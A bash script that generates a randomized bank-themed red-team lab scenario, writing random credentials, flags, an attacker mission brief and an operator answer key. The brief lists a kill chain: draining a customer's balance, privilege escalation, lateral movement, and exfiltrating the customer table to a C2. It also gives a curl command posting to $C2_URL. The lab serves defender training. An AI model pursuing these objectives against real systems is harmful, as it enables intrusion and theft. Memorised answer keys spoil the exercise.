#!/usr/bin/env bash
# =============================================================================
# Generate a fresh, randomized Sirius Bank scenario (HackTheBox-style).
# =============================================================================
# Every run produces a NEW goal: new database credentials, a new victim
# customer, a new privilege-escalation path, and three new flags. Deploy
# scripts for every platform (k8s, Docker, Swarm, Linux VM, Windows) read the
# files written here, so the same scenario can be stood up anywhere.
#
#   ./scripts/new-scenario.sh                 # -> scenarios/<id>/
#   ./scripts/new-scenario.sh --out /tmp/sb   # custom output dir
#   ./scripts/new-scenario.sh --print-dir     # print only the dir (for scripts)
#
# Output (scenarios/ is git-ignored — it holds the answers):
#   scenario.env  every value (input for k8s Secret, Linux + Windows installers)
#   db.env        values for the db tier only       (Docker / Swarm env_file)
#   api.env       values for the app tier only      (Docker / Swarm env_file)
#   c2.env        flag SHA-256 hashes only, so the C2 can validate captures
#                 without knowing the flags (safe to copy to the attacker box)
#   brief.md      the mission brief for the attacker / red team (no secrets)
#   answers.md    the answer key for the operator (secrets — keep private)
#
# Lab use only. All values are random throwaway strings for a sandbox.
# =============================================================================
set -euo pipefail

ROOT="$(cd "$(dirname "$0")/.." && pwd)"
OUT=""
PRINT_DIR=0

while [[ $# -gt 0 ]]; do
  case "$1" in
    --out) OUT="$2"; shift 2 ;;
    --print-dir) PRINT_DIR=1; shift ;;
    -h|--help) sed -n '2,24p' "$0"; exit 0 ;;
    *) echo "unknown argument: $1" >&2; exit 1 ;;
  esac
done

command -v openssl >/dev/null 2>&1 || { echo "openssl is required" >&2; exit 1; }

hex()     { openssl rand -hex "$1"; }
# Alphanumeric only, so values survive sh, cmd.exe, PowerShell, SQL and YAML
# without any quoting gymnastics.
# (|| true: tr gets SIGPIPE when head exits, which pipefail would treat as failure)
alnum()   { LC_ALL=C tr -dc 'A-Za-z0-9' </dev/urandom 2>/dev/null | head -c "$1" || true; }
pick()    { local a=("$@"); echo "${a[RANDOM % ${#a[@]}]}"; }
flag()    { echo "SIRIUS{$(hex 16)}"; }
sha256()  { printf '%s' "$1" | openssl dgst -sha256 | awk '{print $NF}'; }

SCENARIO_ID="SB-$(date +%Y%m%d)-$(hex 2)"
OUT="${OUT:-$ROOT/scenarios/$SCENARIO_ID}"
mkdir -p "$OUT"
chmod 700 "$OUT"

# Victim: one of the seeded customers (services/db/sql/seed.sql) becomes the VIP.
VICTIM_USER="$(pick susan marcus aisha kenji lena omar)"
VICTIM_PASSWORD="$(alnum 14)"
VICTIM_BALANCE="$(( (RANDOM % 47500) + 2500 )).$(printf '%02d' $((RANDOM % 100)))"

DB_APP_USER="$(pick svc_ledger core_app teller_svc ledger_api bankapp_rw)_$(hex 2)"
DB_APP_PASSWORD="$(alnum 20)"
DB_ADMIN_PASSWORD="$(alnum 24)"

LINUX_PRIVESC_VECTOR="$(pick sudo suid)"
WINDOWS_PRIVESC_VECTOR="$(pick service task)"

FLAG_USER="$(flag)"
FLAG_ROOT="$(flag)"
FLAG_DB="$(flag)"

umask 077

cat >"$OUT/scenario.env" <<EOF
# Sirius Bank scenario $SCENARIO_ID — generated $(date -u +%Y-%m-%dT%H:%M:%SZ)
# SECRET: contains the answers. Do not commit, do not give to the attacker.
SCENARIO_ID=$SCENARIO_ID
DB_NAME=siriusbank
DB_APP_USER=$DB_APP_USER
DB_APP_PASSWORD=$DB_APP_PASSWORD
DB_ADMIN_PASSWORD=$DB_ADMIN_PASSWORD
VICTIM_USER=$VICTIM_USER
VICTIM_PASSWORD=$VICTIM_PASSWORD
VICTIM_BALANCE=$VICTIM_BALANCE
LINUX_PRIVESC_VECTOR=$LINUX_PRIVESC_VECTOR
WINDOWS_PRIVESC_VECTOR=$WINDOWS_PRIVESC_VECTOR
FLAG_USER=$FLAG_USER
FLAG_ROOT=$FLAG_ROOT
FLAG_DB=$FLAG_DB
FLAG_SHA256_USER=$(sha256 "$FLAG_USER")
FLAG_SHA256_ROOT=$(sha256 "$FLAG_ROOT")
FLAG_SHA256_DB=$(sha256 "$FLAG_DB")
EOF

cat >"$OUT/db.env" <<EOF
SCENARIO_ID=$SCENARIO_ID
POSTGRES_USER=postgres
POSTGRES_PASSWORD=$DB_ADMIN_PASSWORD
POSTGRES_DB=siriusbank
DB_APP_USER=$DB_APP_USER
DB_APP_PASSWORD=$DB_APP_PASSWORD
VICTIM_USER=$VICTIM_USER
VICTIM_PASSWORD=$VICTIM_PASSWORD
VICTIM_BALANCE=$VICTIM_BALANCE
FLAG_USER=$FLAG_USER
FLAG_DB=$FLAG_DB
EOF

cat >"$OUT/api.env" <<EOF
SCENARIO_ID=$SCENARIO_ID
DB_APP_USER=$DB_APP_USER
DB_APP_PASSWORD=$DB_APP_PASSWORD
DB_ADMIN_PASSWORD=$DB_ADMIN_PASSWORD
PRIVESC_VECTOR=$LINUX_PRIVESC_VECTOR
FLAG_ROOT=$FLAG_ROOT
EOF

cat >"$OUT/c2.env" <<EOF
SCENARIO_ID=$SCENARIO_ID
FLAG_SHA256_USER=$(sha256 "$FLAG_USER")
FLAG_SHA256_ROOT=$(sha256 "$FLAG_ROOT")
FLAG_SHA256_DB=$(sha256 "$FLAG_DB")
EOF

cat >"$OUT/brief.md" <<EOF
# Mission brief — Sirius Bank ($SCENARIO_ID)

You have network access to the Sirius Bank customer portal and nothing else:
no accounts, no credentials. Everything below must be earned.

| # | Objective | Privilege needed | Where |
|---|-----------|------------------|-------|
| 1 | **User flag** | none beyond the web app's own service account | inside the bank's customer data |
| 2 | **Drain the VIP** | app service account | move the VIP customer's whole balance out |
| 3 | **Root flag** | root / SYSTEM on the application server | \`root.txt\` |
| 4 | **DB flag** | code execution on the database server (lateral movement) | \`db-flag.txt\` |
| 5 | **Exfiltrate** | any | ship the customer table to your C2 |

- Flag format: \`SIRIUS{32 hex chars}\`. Values change on every deployment.
- Submit flags to your C2: \`curl -X POST -H 'X-Flag-Name: user|root|db' --data 'SIRIUS{...}' \$C2_URL/flag\`
- The attack is meant to be **observed by the defenders' EDR/XDR**. Don't
  bother with evasion; go for a complete, visible kill chain.
EOF

cat >"$OUT/answers.md" <<EOF
# Answer key — Sirius Bank ($SCENARIO_ID)  [OPERATOR ONLY]

| Item | Value |
|------|-------|
| VIP victim (baseline web login) | \`$VICTIM_USER\` / \`$VICTIM_PASSWORD\` |
| VIP starting balance | \$$VICTIM_BALANCE |
| DB app account (in app config) | \`$DB_APP_USER\` / \`$DB_APP_PASSWORD\` |
| DB superuser (root-only file on app server) | \`postgres\` / \`$DB_ADMIN_PASSWORD\` |
| Linux priv-esc vector | \`$LINUX_PRIVESC_VECTOR\` |
| Windows priv-esc vector | \`$WINDOWS_PRIVESC_VECTOR\` |
| User flag (\`secure_messages\` table) | \`$FLAG_USER\` |
| Root flag (\`/root/root.txt\` or \`C:\\ProgramData\\SiriusBank\\secure\\root.txt\`) | \`$FLAG_ROOT\` |
| DB flag (\`/var/lib/postgresql/db-flag.txt\` or \`C:\\ProgramData\\SiriusDB\\db-flag.txt\`) | \`$FLAG_DB\` |

Check a submitted flag: \`./scripts/check-flag.sh $OUT 'SIRIUS{...}'\`
EOF

if [[ "$PRINT_DIR" -eq 1 ]]; then
  echo "$OUT"
else
  echo "[scenario] $SCENARIO_ID written to $OUT"
  echo "[scenario]   attacker brief : $OUT/brief.md"
  echo "[scenario]   answer key     : $OUT/answers.md   (keep private)"
  echo "[scenario]   victim login   : $VICTIM_USER / $VICTIM_PASSWORD"
fi
